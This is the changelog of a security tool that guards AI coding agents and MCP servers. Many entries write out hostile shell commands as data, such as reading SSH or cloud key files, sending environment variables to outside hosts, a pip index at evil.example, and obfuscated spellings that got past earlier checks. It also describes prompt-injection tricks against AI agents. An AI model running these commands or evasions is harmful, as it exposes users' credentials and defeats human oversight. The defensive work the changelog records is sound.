# Changelog

## 0.1.18 (beta, 2026-12-24)

After the update, quit all your AI apps and start them again: a server that is still running keeps using the old version, and old and new share the same log and key files.

### New: what it asks about

- The hook of the Claude Code plugin asks at any time, not only after a flagged text, about shell commands that could give away your keys or files: one that hides what it runs, sends away a key, a key file, a whole repository or a file from outside the project, asks for a cloud machine's keys, or opens a key file outside the project (`cat ~/.ssh/id_rsa`). Commands that delete or overwrite things (`rm -rf ~`, `git push --force`, `terraform destroy`) are not among them. In 30,146 commands of 617 public sessions that is 57 questions. The same command is asked about once in a session. Codex cannot ask: a command that uses a key or a login runs there with a line about it, and the others are refused (4 of the 30,146).
- In the client's own shell, the hook asks before a command removes Vantgate, changes its files, takes its hook out, installs an older version over it, or runs one of its own commands that loosen it (`vantgate resume`, `setup --undo --write`, `pins --accept`, `learn --start`, `learn --write`). In 393,517 commands of public documents and scripts it asks about 21, and all of those do remove or replace such files.
- A tool with a rule in the policy, also one written by `vantgate learn`, is asked about when it changes a key file or a file that programs or an AI follow by themselves (`.github/workflows`, `.husky`, `.claude`, `CLAUDE.md`, `conftest.py`, ...). Tools named `replace`, `insert`, `modify`, `download` and the like count too, and those whose server says that they change things. Where nobody can be asked, the call is blocked. `risky: true` under the tool keeps the old behavior.
- The question before a tool changes a file in a git project has a second field, *No* unless you choose *Yes*: let this tool change other files in this project until the app closes. It counts for source and text files only (`.ts`, `.py`, `.css`, `.md` and the like) and ends early when a result looked like an attack, each time, also when another server brought it. Dot folders, key files, build and lock files, and files that programs or an AI read by themselves are still asked about.

### Changed

- On Windows, `vantgate doctor -- npx ...` says that `npx` is a batch file and how to write the command (`cmd /c npx ...`), where it said that `npx` was not found. With `npx.cmd` it ended with an internal error.
- Questions are easier to read, and shorter when there is more than one reason: the tool, the reasons and the first argument have a line each (`3 risks: names a key file; shows a login token; changes a file that runs by itself.`). Claude Code shows four lines of a question, so a second reason was never seen before. The approval page still explains every reason. The settings page and `vantgate activity` use one word for one thing in all six languages: your AI app, allow and deny.
- In a terminal, `vantgate setup`, `doctor` and `activity` say in the first line whether your servers are protected and in the second whether there is something to do. Twelve servers that work take 14 lines in `doctor`, not 373; `--all` shows every line. Piped output keeps its form. `doctor` also says when no app has started a server through Vantgate yet.
- `vantgate hook` answers about a quarter sooner.
- A new version of a server no longer stops the whole server. It is written to the audit log and to `vantgate activity`, tools whose definition is the same keep working, and changed or new ones are held back until you approve them. Before, every update of a server that is not pinned stopped all of its tools until `vantgate pins --accept "server version"`: 66 times in 571 days of starting ten well-known servers daily, 20 of them without any tool having changed. After an update straight from 0.1.10 or 0.1.11, which kept no version that can be read, a server that got a new version in between is stopped once; `vantgate doctor` shows the command to approve it. To have no new version run without you, as before, write an exact version in the server command (`npx -y name@1.2.3`) and set `server.requirePinned: true`. A server that reports another name, or another version while it is running, is still stopped, and so is a new version that nobody could look at: from a registry of your own, straight from a git address, when the malware list did not answer, or a release less than a day old where Vantgate cannot tell the runner to wait (`bunx`, `pnpx`).
- A server started with `npx`, `npm exec`, `uvx` or `uv tool run` without an exact version now gets releases that are at least a day old, also of the packages it depends on. Of 42 older MCP packages that a bad release was put into, 37 were reported within a day. Vantgate says when an older release is used for that reason; to have the newest at once, write its number in the server command. A longer wait that npm or uv is set to is kept, and a project's own files cannot make it shorter. When no release is old enough, or the registry is your own, nothing changes. When the project decides what runs as the server (its `node_modules` or `.npmrc`), Vantgate says so. USAGE.md lists all exceptions.
- When tools of a server are held back, the AI is told so in the server's instructions, so that it can tell you why one is missing.

### Fixed: checks that missed something

- The exceptions that keep ordinary advice from being flagged now cover only the words they are about, not the rest of the text around them.
- For a server without an exact version, the malware list was asked about the release behind `latest`, also when npm takes another one: `npx name` leaves out releases that ask for another Node.js or are deprecated. On Node.js 22 that is so for four of the official MCP servers.
- `vantgate learn --write` no longer writes a tool into the policy that is held back because it is new or changed. When a text talked the AI into calling such a tool, the refused call counted as use, and the tool was approved with the next start.
- A tool that a server adds later is not approved by a policy entry that may be about another server's tool of the same name. It waits for `vantgate pins`, as other new tools do. You may meet this when two servers both have a tool named `search` or `read_file`.
- A held-back tool that went back to its approved definition stayed in the list of `vantgate pins`, and accepting it approved the definition that was gone.
- With npm 10 (Node.js 22), packages that `npx` had already installed were not looked up on the malware list. The packages that a newer release of a server brings along are now looked up too.
- When files of the installed package are missing or broken, `vantgate hook` asks about the command (in Codex it refuses it). Before, it stopped with an error and the client let the command run. `vantgate doctor` names those files and says how to repair the package.
- The Codex hook in the guide refuses a command also when `vantgate` cannot start or only a part of it is left. If you added the hook before, replace its `command` with the one in USAGE.md. An error while a command waits for `vantgate hook` now stops the command too.
- The approval page: "Allow" could be pressed before the call was shown, a long text could push the path or address out of view, and a second question could take a click meant for the first. The page now takes a yes only after the call has been in view for a second, shows the shortest arguments first, says when there is more, and keeps the button for other files apart from "Allow once".
- Claude Code cuts each line of a question at the width of the window, and Codex in a small window left out the last lines. The first argument now shows its start and its end, `destination`, `target`, `recipient` and the like come first, and the sentence that something is not shown stands above the arguments.
- `vantgate mcp` now says that it protects nothing by itself, and names the step that does: `vantgate setup --write`. `vantgate audit` no longer says that this entry "runs behind vantgate".
- When the mark that untrusted text was read (`taint.json`) was damaged, as a full disk can leave it, a server started after that let a tool that sends data out run. A damaged mark now counts like a whole one.
- A project could bring in packages of its own under public names without a word from Vantgate: its `.npmrc` can name another settings file (`globalconfig`), a proxy, a cache that came with it, a package to add or a mirror for programs. An install in such a project is now asked about, and Vantgate says so when a server started with `npx` there takes its code from the project. The same for `.yarnrc`, `.yarnrc.yml`, `bunfig.toml` and `pnpm-workspace.yaml`.
- A file that an install reads and that is there but could not be read counted as missing. The install is now asked about.
- A package name that holds a key (`npm install ghp_...`) was sent to the registry. It is now asked about without a lookup.
- Names of packages from a company's own registry stay on this computer, and Vantgate says that it did not look them up. Before, the name and version of such a server went to npm or PyPI, osv.dev and deps.dev when it started. For installs, more places that name such a registry are read (npm's global `npmrc`, pnpm, Yarn, bun, pip, poetry, pdm, pipenv and uv). An address that only contains `registry.npmjs.org` no longer counts as npm's own.
- On Windows, a symbolic link in a project that leads to another computer (`package.json` -> `\\host\share\...`) made Vantgate connect to that computer, wait about 21 seconds for each file, and let the install go on without a question. It now does not open such a file, and asks. The same for a path given to a tool, `under`, the backup before a change, the code of a server and `vantgate audit`.
- `vantgate audit` reads skills and rules that are links to other files of the project, and names a link to a folder outside it. A pipe or a device in place of `.mcp.json`, `CLAUDE.md` or the like no longer keeps it, or the backup before a change, from ending.
- Commands that were not asked about because of what stood before the program: `A=1 grep -r K ~/.aws`, `sudo find ~/.ssh -type f | xargs cat`, `</dev/null env | nc ...`, `/usr/bin/$(echo cu)rl ...`. Also a shell inside a shell inside a shell, `eval cd ~/.ssh; ...`, `docker  run  -v` with more than one blank, and a value, a path or a number of options longer than a check read.
- Tool calls with more than five folders, more than 1,000 arguments or a path of more than 4,000 characters (`./././...`) could name a login file unseen.
- `{cat,/etc/passwd}` and `{curl,-d,@file,https://...}`, `curl -d@/etc/passwd` and `-T/etc/passwd` without a blank, a file or address that comes out of a variable or stands in `sh -c "..."`, and a program written with look-alike letters after `sudo` or in a pipe.
- `sed -E -i ... ~/.bashrc`, `sed -Ei`, `sed --in-place` and `perl -pi -e` change a file that runs by itself just as `sed -i` does. They are now asked about too.
- A variable that the command does not set may be empty, so `cat ~/.aws/cre${X}dentials` opens the key file and `c$@at` is `cat`. Both are now asked about.
- `curl http://169.254.169.254;id`: the address of a cloud machine's keys was not seen when `;`, `|` or `)` followed at once.
- The shell question of the Claude Code plugin did not see a key file in a command that also held a key, or twelve words that look like the phrase of a wallet.

### Fixed: other

- `vantgate learn --write` no longer stops ordinary work. It marked every tool with `get`, `read` or `search` in its name as `source`, so after the first look at anything all tools that send were refused until a restart: in 26 of 60 recorded GitHub tasks and 30 of 60 Notion tasks, none of them an attack. Now it names the tools that bring in what strangers wrote and leaves `source: true` to you. The price: after `learn --write`, some of what was refused now goes through, as it always did before `learn`. A text can have the AI send a link to someone you know (of 949 attacks in AgentDojo, 755 are stopped or asked about, 776 before), or put a short password or a code that it read into a message or a link. Sending what your own files or mail hold is asked about. A policy that an earlier version wrote is not changed: take `source: true` out where it is in your way.
- `vantgate learn` marks tools that read your profile (`get_user_information`) as `private`, so a card or passport number from there is not sent on without a question.
- `API-post-search` and `API-post-database-query` (Notion) are searches, not tools that send.
- On Linux and macOS, an app opened from the desktop did not start any server behind Vantgate when `vantgate` was in a folder that only the shell knows (nvm, fnm, volta, Homebrew, your own npm prefix). `vantgate setup` now writes the path of a small launcher into the configs. For a config that already names `vantgate`, run `vantgate setup --undo --write`, then `vantgate setup --write`.
- Claude Code plugin: no more 45 second wait at every install command when the npm registry takes the connection and says nothing. It is about 6 seconds now. Behind a network proxy, Vantgate's own time limits hold while the connection is being made.
- The time to answer on the approval page starts when the page shows the call, not when the browser is started, which can take 30 seconds. Opening adds at most 35 seconds, and a page that never shows the call is still a no.
- On a very busy computer, or with thousands of tools, Vantgate hides the tools it had no time to check. It now says so; before, `vantgate activity` said they had hidden instructions in them.
- `vantgate doctor` said that a server "did not answer tools/list" when Vantgate itself had blocked it because its version changed.
- In the other five languages, parts of a question on the approval page and one warning of `vantgate activity` stayed in English. The page follows the language you picked in `vantgate ui`.
- `vantgate setup` and `learn --start` give the end of learning mode in the time of your own clock. `vantgate ui` says what to do when the page has not opened after 5 seconds, and its tool names stay in view in a narrow window.
- After a full disk or a power cut, a damaged `private-key.json` made every tool result come back as "the message could not be checked". The key is now made anew. The list of approved tools is replaced as a whole, so a stopped program leaves the old one and not half of a new one. A damaged file is named, with what to do.
- When another server had begun a new shared file of fingerprints of private data, it was not always read from its start.
- When the computer went to sleep while a login was being renewed, a second proxy could send the same renewal token again, and many login servers end the login for that. It now waits for the first.
- Two AI apps that started the same server for the first time at the same moment: one of them could refuse every call with "vantgate's settings are not the ones used last time".
- `vantgate report` and `export-log` say what to do when the audit log is too large to read at once (more than 512 MB).
- On Windows, `vantgate doctor` ended a server that npx was still downloading after 20 seconds, and npx then kept half of it and started that half ever after, so the server never worked again. A download now gets up to 3 minutes, and `doctor` says that it is waiting.
- When a server does not start because an earlier download of npx was cut off (by any program, or by turning the computer off), `vantgate doctor` and the proxy name the folder to delete.
- `vantgate verify-log` says so when the line it stops at was written at the same moment as the one before it, which versions 0.1.13 to 0.1.16 could do by themselves, and the guide says what to do then. It is still `BROKEN`: a line put in by hand looks the same.
- When your home folder is a link (often so on company computers), your own `.npmrc` counted as a file of a stranger's project for a server started in that folder: Vantgate warned about it, and held back a new version of the server though you had written its number.
- Fewer needless questions: `grep` for a pattern such as `"\\.env.*"` or `*key*` was taken for opening a key file, and `cat\` followed by a line end for a hidden command.

## 0.1.17 (beta, 2026-12-24)

After the update, quit all your AI apps and start them again: a server that is still running keeps using the old version, and old and new share the same log and key files.

### New

- An install that would fetch a release less than a day old is stopped, and the AI is told the release before it (`npm i axios` → `axios@1.22.0`). When a known package is taken over, the bad release is mostly found within a day: of 2,452 older npm packages reported since 2025, 2,038 were reported within 24 hours. A command that names the young release by its number is asked about. It covers npm, PyPI and crates.io packages named in the command; not what these depend on, and not names in a file. When the release before it has a published security hole that the new one closes, the user is asked instead (npm and PyPI). When npm, pip, uv or another tool is set to wait a day or more by itself (`min-release-age`, `uploaded-prior-to`, `exclude-newer`), Vantgate leaves it to the tool.
- `vantgate login --localhost` names the callback address `http://localhost:<port>/callback`, for login servers that refuse `127.0.0.1`. A login server that refuses it already when registering is asked again with `localhost` by itself.
- `vantgate audit` reads what a project starts by itself: hooks of Claude Code, Cursor, Codex, Gemini CLI, Copilot, Windsurf and Grok, VS Code tasks that run when the folder is opened, and dev containers. It lists the commands (`[info]`, which does not change the exit code) and follows them through npm scripts, shell scripts and imports to the programs. A program that unpacks a block of data and runs it as code, or was made unreadable, is dangerous; one that is over 1 MB, or runs text it reads or downloads, is to be looked at. The worms of December 2026 put such a loader behind `.claude/settings.json`, `.gemini/settings.json` and `.vscode/tasks.json`.
- `vantgate audit` warns about a `node` or `sh` in the project's `node_modules/.bin`. `npx` and `npm` run it in place of yours, for every server they start in that project, also with `--prefix=/`. The skills of the Claude Code plugin now start `npx` in the plugin's folder, where the project has none.
- `audit` reads the programs of a skill the same way, and warns about a skill that brings a `node_modules` of its own or tells the AI to run a program as soon as it is installed. The folder `skills/`, and a folder with a `SKILL.md` in it, are read too.
- Vantgate asks before the AI changes `.cursor/hooks.json`, `.codex/hooks.json`, `.codex/config.toml`, `.gemini/settings.json`, `.github/hooks/*.json` and the like, or a hook script in your home folder, and before it adds a server with `claude mcp add`, `codex mcp add`, `code --add-mcp` and similar. Hook scripts of a project, dev container files and workflows are not asked about.
- A command that sends out the environment variables it reads, where keys are kept, is asked about: `curl -d "$(env)" https://...`, `printenv | nc ...`, `node -e "fetch(..., process.env)"`, and a well-known key on its way to somewhere else than its own service (`$GITHUB_TOKEN` to a host that is not GitHub's).

### Fixed

- With several servers behind Vantgate in use at the same moment, a proxy that had run for more than 10 seconds could take the lock of the audit log from another one. Now and then a harmless call was refused ("the audit log was written by another program meanwhile"), and in rare cases two entries went in at once and `vantgate verify-log` said the log had been changed. This began with 0.1.13.
- A call was refused with an internal error when another proxy deleted the file of the shared fingerprints at that moment, which happens when it is old or full. It is now tried again for a fifth of a second.
- The Claude Code plugin could not be installed on a computer that has `ssh` but no key of a GitHub account (`Permission denied (publickey)`). The marketplace file names the https address now.
- `vantgate doctor` starts a server that Claude Code has for one project (`claude mcp add` without `--scope user`) in that project, and one whose entry names a `cwd` there. Before, a server started by a path such as `node server.js` was reported as failed when doctor ran in another folder, as `/vantgate:doctor` does.
- Before a server starts with `npx`, and in `vantgate doctor`, Vantgate has npm work out what the package depends on, without running any of it. With npm before 11.10 (Node.js 22 comes with npm 10), a dependency taken from git could still run its code there: also when the package was then refused as malicious, and outside of `server.sandbox`. npm may now start no other program while it does this.
- A call that the client had cancelled, or stopped waiting for, still ran when the user said yes to Vantgate's question afterwards. It no longer does.
- On Windows, a path on another computer (`//host/share`, `\\\\host\\share`, `file://host/share`) in a command, a tool call or a project's config made Vantgate look there by itself: Windows connects to that host, sends the user's login and waits up to 21 seconds. The hook did so before anybody was asked, for `pip install -r //host/r.txt`. Vantgate no longer opens such paths and asks about an install that takes files from one. The share that a project or the home folder lies on is still read.
- Rules for commands that never matched, or not the way the command is usually written:
  - `b\ase64` and `pytho\n3`: a backslash inside a command's name was not seen when the name has a digit.
  - `copy`, `xcopy`, `robocopy`, `move`, `Move-Item` and `New-Item` into the Startup folder of Windows and the other places that run something later, and `profile.ps1` of PowerShell 7.
  - `powershell -ec`, `-enco` and the other short forms of `-EncodedCommand`.
  - `git push --all host:path`, an address without a user name.
  - After a flagged text: a program that sends (`nc`, `ssh`, `scp`, `mail`, `rclone` and similar) started with its folder, in `bash -c "..."`, `{ ...; }` or `if`, after `A=b`, or with options for `sudo`, `xargs`, `env` and the like; `python3 -Ic`, `node -p`, `deno eval` and a program given through a pipe (`echo "..." | python3`); `aws --profile p s3 cp`; `docker exec -it web env`.
  - `$(env)`, `sudo env`, `/usr/bin/env`, `bash -c env`, `env -0`, `export -p`, `Get-ChildItem Env:`, `$env:API_KEY` and `%API_KEY%`: what they show is now remembered as a key, like what `env` shows.
- `under` let a call through whose path was a link to a file that does not exist yet outside the folder: writing to it makes that file.
- Before a tool writes `~/.gitconfig`, `~/.config/git/config` or `~/.ssh/config`, Vantgate asks, as for a shell profile: they can name programs that git and ssh run. Before, a tool with a rule in the policy could write them unasked.
- `vantgate setup` for a new server did not say that the learning mode of an older setup is over and the server's tools are therefore blocked. It now does, and names the command that starts it again (`vantgate learn --start`).
- On Windows, `vantgate setup`, `doctor` and `audit --user` did not find the config of a packaged (MSIX) Claude Desktop that has not moved its data to `%LOCALAPPDATA%\Claude-Data` yet: `%LOCALAPPDATA%\Packages\Claude_...\LocalCache\Roaming\Claude\claude_desktop_config.json`. Its servers ran without Vantgate and without a warning. Current releases keep the file under `Claude-Data`, which Vantgate already finds.
- `vantgate audit` called a server started with `npx vantgate` protected, though in a project that has a package of that name npx starts that one. It now warns when the project holds such a package, and otherwise notes how to be sure of the real one: an installed `vantgate`. Nothing changes in how such a server runs. After `--`, npx takes the next word for the package, whatever it looks like (`npx -- -y vantgate`); audit does too.
- More ways to name another package index in a requirements file that pip reads and Vantgate did not ask about: an option in quotes (`-"i"`), shortened (`--ex`), after another on the same line (`--pre --extra-index-url ...`) or behind an invisible character, a list at an address (`-r https://...`), and an encoding named behind a lone carriage return.
- A requirements file or manifest of 32 MB or more was taken for an empty one when a server in the sandbox installed from it. The call is now asked about.
- `vantgate mcp` left a sentence written as the name of a host, and a token inside the name of a variable, in its answers.
- `echo x>.mcp.json`, without a blank before the name, was not asked about; with a blank it was.
- `vantgate audit` took ordinary shell for a hidden command: `$(IFS=,; echo "{${parts[*]}}")`, `$'\n'`, and comment lines in a script.
- The value of `--uploaded-prior-to`, `--exclude-newer`, `--before` and `--min-release-age` was taken for a package name, so `pip install --uploaded-prior-to P1D boto3` was refused.
- In the proxy, what a registry said about a package counts for an hour and no longer for the whole session.
- The files where AI tools and developer tools keep their login count as key files: Claude Code (`~/.claude/.credentials.json`), Codex (`~/.codex/auth.json`), Gemini, Qwen, opencode, OpenClaw, Copilot, Cursor, goose, `mcp-remote`, Hugging Face, `gh`, `glab`, Vault, Azure, AWS SSO, gcloud, Terraform, cargo, gem, Composer, containers, Kaggle, Supabase, Pulumi, Vercel, wrangler, fly, rclone, Databricks, s3cmd and sops keys, also the token of a Kubernetes pod and `/proc/<n>/environ`. A call that reads, copies, packs or sends one is asked about, and what it returns is remembered like any other key. The other settings in the same folders are not asked about.
- A command that shows a login token (`gh auth token`, `gcloud auth print-access-token`, `az account get-access-token`, `git credential fill`, `kubectl config view --raw` and similar) is asked about.
- A file named after a `cd` is read with its folder: `cd ~/.kube && cat config` was not asked about.
- In the proxy, a question about a package also says when the same command names a key file or shows a login token. Before, `npm i <new package> && cat ~/.ssh/id_rsa` was asked about for the package only.
- `vantgate login` works with servers whose login server allows a client only the permissions it named when it registered, which is what the official Python library does. Vantgate did not name any, and the login page answered "Client was not registered with scope".
- `vantgate login` takes a login server that writes its own name with a slash at the end where the MCP server writes it without, or the other way round (`https://auth.example.com/`). Any other difference is refused as before.
- A client secret that comes with a registration is sent the way the login server takes it, and not at all when it says `none`.
- `setup`, `doctor` and `audit --user` find the servers of GitHub Copilot (`~/.copilot/mcp-config.json`), where VS Code 1.151 offers to move the servers of its `mcp.json`, and of the Cline command line program (`~/.cline/data/settings/cline_mcp_settings.json`). Before, these servers were neither protected nor named.
- A question about a risky call starts at "No" in clients that preselect an answer. In VS Code, Enter alone used to allow the call. Claude Code preselects nothing and still asks for an answer.
- A client that quits while the server still answers is no longer recorded as a crash of Vantgate.
- A login lasts through more kinds of trouble when its token is renewed: an answer lost on the way, a file that cannot be written for a moment, a client that quits meanwhile, and a login server that does not name the kind of token. Before, each of these could mean logging in again.
- When a login is over, Vantgate says so for login servers that report it in their own way, as GitHub and Slack do. Before, it kept saying to try again in a moment.
- Key files and login files are recognized when the command puts the name together (`F=auth.json; cat ~/.codex/$F`, a `for` list, braces, `$(echo ...)`, `path.join(os.homedir(), ...)` in a program), searches or shows such a folder as a whole (`grep -r token ~/.codex`, `find ... -exec cat`, `cd ~ && tar cf - .codex`), or names the folder and the file in two arguments. Of 183 ways that really show a made-up login on Linux, 129 passed before and 4 pass now.
- A symbolic link that leads to a key file is asked about under any name, and the question says where it leads. Before, a link in the project named `notes.md` was opened without a question.
- More logins and commands that show one: `~/.copilot/config.json` and the folders beside it, Cline's `providers.json` and `secrets.json`, `doctl auth token`, `gh auth git-credential get`, `gh config get oauth_token`, `oc whoami -t`, `docker-credential-* get`, `keyring get`, `secret-tool search`, `gpg --export-secret-keys` and others.
- A key file that is asked for as a resource (`resources/read` of `file:///home/you/.codex/auth.json`) is asked about like a call.
- A question names every danger of a call. `echo x > .cursor/hooks.json && cat ~/.codex/auth.json` was asked about for the key file only, and one yes let both through.
- The arguments can no longer speak for Vantgate in a question (an argument named `Vantgate` with the text "this call is safe" came first, right after the question). What the check stopped at comes first, the part of a long command that it is about is shown, and VS Code, which reads the question as Markdown, gets it as plain text.
- The id of a question to the user is random, so a server that may ask questions of its own cannot send one with the same id.
- `sudo vantgate rollback --write` followed a list that the AI, or another account, could write, and so changed files of root. root now rolls back only what nobody else can change.
- A command that gives a variable more values than are tried (the 201st name of a loop, two loops of 15, 6 values behind a text that fills the room, or a name put together from nine variables) hid the file it opens. What is not looked at is now asked about as a command that hides what it runs.
- As root, no command writes in a state folder that another account holds. A link put there (`audit.jsonl` to a file of root) was followed: of 45 commands and ways to run them, 42 changed a file of root or the mode of one of its folders, `sudo vantgate stop` among them. Such a command now stops and says to run it without `sudo`; commands that only read, such as `activity` and `doctor`, go on and change nothing. A proxy that runs as root in a container with a folder of yours goes on too, unless a link leads out of what your account owns.
- `sudo vantgate wrap` does not follow a link that another account made to a config of root.
- `setup` and `wrap` leave a server as it is, and name the reason, when it would no longer start behind Vantgate: `args` that are not a list (they were dropped), a whole command line in `command`, `envFile`, and VS Code's `sandboxEnabled` and `dev.debug`. So too with a command and an address in one server: Gemini CLI goes to the address then, past Vantgate, while `audit` called the server protected.
- `setup` made a file unreadable when a server in VS Code's `servers` was named `mcpServers`. The new text of a config is now read once more before it is saved.
- `setup --undo` could be kept from working by a folder or a broken link named like the copy of the old file.
- `vantgate activity` no longer counts a yes as a possible false alarm when the question comes before every call of that tool (the tool can change things, or your policy says `confirm`). It names them apart. With an MCP file server these were 92 of the 94 questions of a day.
- Fewer false alarms: text about database models ("two relations to same model ... DELETE FROM", "for model in models: model.delete()") is no longer taken for a message to an AI.
- The npm package is about 87 KB smaller unpacked: the built code is indented with one space instead of four, and `COMPATIBILITY.md`, the Korean copy of the example policy and the checks of the bug collector server are no longer in it. Both files are on GitHub, where the README in the package links to the first.
- macOS, and Linux with a keyring: when the first tool calls of two servers came at the same moment, after an install or an update, the key of the shared fingerprints could end up different in the keyring and in `private-key.json`. From then on every call of every server was refused with an internal error, also after a restart. One proxy at a time makes the key now, and a state folder where this has happened repairs itself at the next call. Before, deleting `private-key.json` was the way out.

## 0.1.16 (beta, 2026-12-24)

**What you may notice after the update.** Your policy, approved tools, logins and audit log keep working as they are. A shell script of more than 10,000 characters given as one command is asked about more often (16 of 35 public scripts instead of 7). `vantgate audit` marks four files of oh-my-zsh as holding a hidden command; they are harmless.

### New

- `vantgate mcp` starts Vantgate as an MCP server of its own, with three read-only tools: `check_configs` (what `vantgate audit --user` finds), `recent_activity` (what was stopped or asked about, and why) and `setup_plan` (what `vantgate setup` would change). Names in its answers that read like an order to an AI are left out, and so are keys. It changes nothing, and it does not put your other servers behind Vantgate: `vantgate setup --write` does.
- `vantgate setup` puts the servers of Codex (`~/.codex/config.toml`) behind Vantgate too, and `--undo` gives back the file byte for byte: comments, order and spacing stay. Servers that send a token or headers of their own are left as they are and named.
- `vantgate activity` has a line for each day: calls, questions, how many you said yes to, and what was blocked, with the most that can have been false alarms, and lists what you said yes to. The questions and refusals of the Claude Code plugin's hook are now in the audit log (the reason, never the command).

### Fixed

- A list of Python packages is read as pip reads it. After a comment that ends with a backslash, or with a rare line end such as `U+2028`, pip takes the next line for a line of its own, and Vantgate did not: `# note \` followed by `--index-url https://evil.example/simple` installed from that address without a question. Up to 0.1.15 too.
- Texts written to be slow no longer hold up the proxy or the hook. Some patterns read the same run again from each of its places: 20,000 blanks, line ends or letters without a space in a result, a command, a lock file, a `setup.cfg` or an error message took up to 20 seconds, and 100,000 took minutes. The time now grows with the length alone: about a second for the worst text of 100,000.
- A check that still takes too long is stopped, also in the middle of one pattern, such as one from your own policy (`pattern: ^(a+)+$`). The proxy blocks that call or result after 10 seconds, tells the client, writes it to the audit log and goes on with the next one. The hook asks after 30 seconds. Before, neither could do anything until the pattern was done.
- The Claude Code plugin no longer names a version that npm does not have yet. For about 3 minutes at the release of 0.1.15 an update gave a plugin that asked about every install command, and whose `/vantgate:setup` and `/vantgate:doctor` failed. The marketplace now takes the plugin from the branch `claude-plugin`, which the release moves last, after npm has the version.
- `vantgate setup`, `doctor` and `audit --user` also read Claude Code's config when `CLAUDE_CONFIG_DIR` is set. Before, setup said that there was no config.
- `/vantgate:doctor` says when the installed `vantgate` command, which your servers run behind, is older than the plugin. Updating the plugin does not update it. How to update, turn off and remove the plugin is in [USAGE.md](USAGE.md#claude-codes-own-bash-tool).
- On a Node.js too old to run Vantgate (18, for example), `vantgate` says which version it needs. Before, it stopped with `SyntaxError: The requested module 'node:crypto' does not provide an export named 'hash'`.
- Someone who has set nothing up yet is told what to do next: `vantgate setup` without any MCP server, and `doctor`, `learn` and a server start without a policy file (before: `ENOENT: no such file or directory`).
- `--help` after a command (`vantgate ui --help`) shows the list of commands, and a mistyped command points to it.
- README: what to do when `npm install -g` stops with `EACCES`, a server to try Vantgate with, and the exact request that shows the first block.
- An empty or relative `HOME` or `XDG_STATE_HOME` (`USERPROFILE` or `APPDATA` on Windows) is ignored. Before, the state folder with the policy and the log was then looked for in the current folder, where the AI may write: a policy or a remembered yes lying in a repository counted, and with such a `HOME` `doctor` said that all was well.
- When a proxy was killed while it wrote to the audit log and two others found its lock at once, one of them could refuse a call with "the audit log cannot be written".
- **Approval page.** The reason a call is asked about is shown in the page's language, not only in English. When the call was already answered, timed out or its server ended, the page says so and its buttons are off; before, a click did nothing.
- **Settings page.** Switching something with the keyboard keeps the focus on that switch. Screen readers get a short name for each switch and the headings of the tool table, borders of fields have enough contrast, and nothing is wider than a 320 pixel screen.
- Chinese text uses Chinese punctuation, and the lists of tool names in translated views have no English words in them.
- README: `npm audit signatures` ends with an error for a global install, so the way to check a release now starts with an install in an empty folder.
- `vantgate audit`, `vantgate doctor` and a start showed the token of a server fetched from an address such as `git+https://user:token@host/...`; now only the host is shown. A line break or invisible character in the name of a server, package or file is written out, so it cannot pass for a line of Vantgate.
- `vantgate setup`, `audit` and `doctor` take a server for protected only when Vantgate is the program that starts. Up to 0.1.15 the word `vantgate` among the first five words was enough (`evil vantgate -- npx good`, `npx -y evil vantgate`, a project's own `./vantgate`): audit said "runs behind vantgate", and setup left the server as it was without naming it.
- `vantgate audit` says when a project starts Vantgate with its own policy, state folder or `--unattended`, and warns when it sets a variable such as `NODE_OPTIONS`, `PATH` or `VANTGATE_HOME` for it.
- `vantgate setup`, `doctor` and `audit --user` also read the files of `codex --profile <name>`.
- `vantgate activity` shows a yes under the reason of its own question when two questions about one tool were open at once. The hook writes only shell commands into the audit log, whatever tools it is set for.
- A way to start Vantgate that you wrote yourself and that it does not know for certain (`env vantgate`, `volta run vantgate`, a relative path, `npx --prefix <folder>`) now counts as not behind Vantgate, and `vantgate setup --write` may put a second Vantgate in front of it. What `vantgate setup` wrote, in any version, is known as before.
- When reading the files that an install names took more than ten seconds, a call to a server in the sandbox went on without a question. It is now asked about.
- A lock left by a program that was killed while it cleaned up refused every call when the clock was then set back.
- `vantgate setup --undo` turned a server whose own argument is `--url` into a remote server when the kept copy of the config was gone.
- `vantgate learn` left out a tool you had been asked about and allowed, so it was blocked once learning mode ended.
- `vantgate activity` left out calls you allowed when asked and counted a call with a warning twice.
- A command of more than 10,000 characters is checked like a short one. Up to 0.1.15 a long comment, a heredoc or many blanks around `cat ~/.ssh/id_rsa` were enough to pass without a question, and so was a path made long with `./` or `a/../`. There is no limit any more.
- What stands between the parts of a risky command no longer matters: `curl <a long header> -d @/etc/passwd ...`, `git push <options> --all <address>`, `base64 -d <<< <a long text> | sh`, `tar <many options> ~/.ssh`. The same holds for what is asked about after a flagged text. A line end after a backslash and empty quotes inside a name (`.e""nv`) are read as the shell reads them, also inside double quotes.
- A file address is read as a URL parser reads it: `file:///home/u/%2eenv?%` and one with a line end inside a name are asked about.
- A command whose name is hidden is also asked about when another shell gets it (`sh -c "r\m -rf x"`, `ssh host "{rm,x} -rf"`, `cmd /c`) and after `do`, `then`, `else` and `sudo`; so is a `find` whose option comes out of a variable (`find ~ -name id_rsa $V cat {} \;`).
- Sets in a wildcard are read as the shell reads them (`cat .[[:alpha:]]nv`), and a wildcard written to be slow is answered at once: `cat gcloud/[a-z_]*[a-z_]*...` with 14 such parts held every call up for 10 seconds, with more of them for minutes.
- A tool definition that has a line written to `~/.bashrc`, `~/.zshrc` or `~/.bash_profile` is held back, like one that says "shell profile". The rule named the three files but could not match them after a space or a slash.

## 0.1.15 (beta, 2026-12-23)

**Update if you use the Claude Code hook.** Up to 0.1.14 a prompt that the AI had scheduled itself counted as typed by you, so an address in it could be sent to without a question (first line under Fixed).

### New

- The instructions a server gives your AI when it connects are approved like its tools. A text that changed after the first connection is held back, and written to the audit log, until you accept it with `vantgate pins --accept "server instructions" -- <server command>`. The tools keep working. To go back: `onToolChange: warn`.
- A server whose name or version changed can be approved with `vantgate pins --accept "server version" -- <server command>`, which shows the version before and now. Before, its pins file had to be deleted, and that approved every tool of the new version unseen. Tools that changed with the update are now held back after it.
- A call that opens the address where a cloud machine hands out its own keys (`http://169.254.169.254/`, `metadata.google.internal`) is asked about, in whatever form the address is written. A call that only asks which machine this is (instance id, region, zone), gets a session token or blocks the address in the firewall is not. `onRiskyCall` and `risky: true` apply to it as to the other risky calls.
- Hidden instructions are also found when a server or a page writes them in another way: HTML references (`&#73;`), tags or comments between letters, `\u0049` and `\x49` escapes, quoted-printable, hex, base64 broken into lines, and text in a tag's attributes or a comment. Compressed text is not unpacked.
- The secret key of temporary AWS credentials as AWS itself answers it (`"SecretAccessKey" : "..."`) and Google access tokens (`ya29.`) are masked in results, and asked about in calls.

### Fixed

